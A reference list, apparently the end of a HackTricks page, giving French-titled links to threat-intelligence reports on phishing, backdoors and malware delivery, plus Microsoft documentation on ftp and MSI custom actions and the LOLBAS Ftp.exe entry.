- [9] [Elastic Security Labs – GrimResource : la console de gestion Microsoft pour l’accès initial et l’évasion](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blog Microsoft Security – Les acteurs de la menace profitent de la période fiscale pour déployer des campagnes d’hameçonnage sur le thème des impôts](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – chaîne de livraison UAT-11587 et porte dérobée Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER élargit son arsenal avec PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - commande ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Type d’action personnalisée 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Options de traitement des valeurs de retour des actions personnalisées](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag : des orcs à la frontière (livre blanc)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - Gorbag : des orcs à la frontière, collecte de renseignements en Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
